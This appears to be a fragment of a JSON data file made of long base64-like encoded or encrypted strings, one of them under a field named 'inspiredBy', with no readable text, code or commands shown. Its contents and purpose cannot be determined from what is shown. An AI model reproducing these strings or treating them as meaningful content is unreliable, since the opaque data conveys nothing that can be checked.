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",
 "inspiredBy": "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